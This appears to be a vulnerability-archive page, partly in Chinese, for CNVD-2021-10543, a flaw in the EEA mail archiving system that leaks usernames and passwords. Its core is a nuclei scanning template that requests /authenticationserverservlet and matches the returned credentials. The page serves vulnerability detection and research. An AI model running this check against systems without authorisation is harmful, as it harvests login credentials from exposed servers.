---
title: 'CNVD-2021-10543: EEA - Information Disclosure'
cve: ''
severity: 高危
type: ''
vendor: ''
product: eea
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-10543.yaml
biupoc_url: https://poc.biu.life/ti/UIP1AJ-bjJYIU4Ncs_OISQxuF2kSGYPn2mjlOykXzgs0tQChz1bg8ZH7nmFSIaXgMIfMhpFBvbsdnSW5GMCtlWIs9XnB
references:
- https://s4e.io/tools/eea-information-disclosure-cnvd-2021-10543
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/MessageSolution-%E9%82%AE%E4%BB%B6%E5%BD%92%E6%A1%A3%E7%B3%BB%E7%BB%9FEEA-%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E-CNVD-2021-10543.md
- https://www.scribd.com/document/779367996/CNVD-2021-10543-MessageSolution-%E4%BC%81%E4%B8%9A%E9%82%AE%E4%BB%B6%E5%BD%92%E6%A1%A3%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-EEA-%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E
- https://www.cnblogs.com/thelostworld/p/14586701.html
- https://github.com/Henry4E36/CNVD-2021-10543
- https://www.shawroot.cc/1887.html
- https://blog.csdn.net/DUANYU23/article/details/115333012
- https://www.cnblogs.com/trevain/p/14651929.html
- https://qkl.seebug.org/vuldb/ssvid-99164
- https://github.com/ping-0day/templates/blob/main/CNVD-2021-10543.yaml
---

# CNVD-2021-10543: EEA - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UIP1AJ-bjJYIU4Ncs_OISQxuF2kSGYPn2mjlOykXzgs0tQChz1bg8ZH7nmFSIaXgMIfMhpFBvbsdnSW5GMCtlWIs9XnB) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：eea
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

EEA is susceptible to information disclosure including the username and password.

## PoC

```yaml
id: CNVD-2021-10543

info:
  name: EEA - Information Disclosure
  author: pikpikcu
  severity: high
  description: EEA is susceptible to information disclosure including the username and password.
  reference:
    - https://www.cnvd.org.cn/flaw/show/CNVD-2021-10543
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-200
  metadata:
    max-request: 1
  tags: cnvd,cnvd2021,config,exposure,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/authenticationserverservlet"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "<username>(.*?)</username>"
          - "<password>(.*?)</password>"
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a004830460221009c58c00e3408c376b82085b2b38b80d7cd37c37089c2bbb78d5b559de41b27c6022100e256cca10815d81273a4c586ec5bb153f49e4495b7b42626cbd16d9cf5a17a18:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2021-10543-eea-information-disclosure.yaml`](../../pocs/2025/2025_cnvd-2021-10543-eea-information-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2021/CNVD-2021-10543.yaml
- https://s4e.io/tools/eea-information-disclosure-cnvd-2021-10543
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/MessageSolution-%E9%82%AE%E4%BB%B6%E5%BD%92%E6%A1%A3%E7%B3%BB%E7%BB%9FEEA-%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E-CNVD-2021-10543.md
- https://www.scribd.com/document/779367996/CNVD-2021-10543-MessageSolution-%E4%BC%81%E4%B8%9A%E9%82%AE%E4%BB%B6%E5%BD%92%E6%A1%A3%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-EEA-%E5%AD%98%E5%9C%A8%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E
- https://www.cnblogs.com/thelostworld/p/14586701.html
- https://github.com/Henry4E36/CNVD-2021-10543
- https://www.shawroot.cc/1887.html
- https://blog.csdn.net/DUANYU23/article/details/115333012
- https://www.cnblogs.com/trevain/p/14651929.html
- https://qkl.seebug.org/vuldb/ssvid-99164
- https://github.com/ping-0day/templates/blob/main/CNVD-2021-10543.yaml
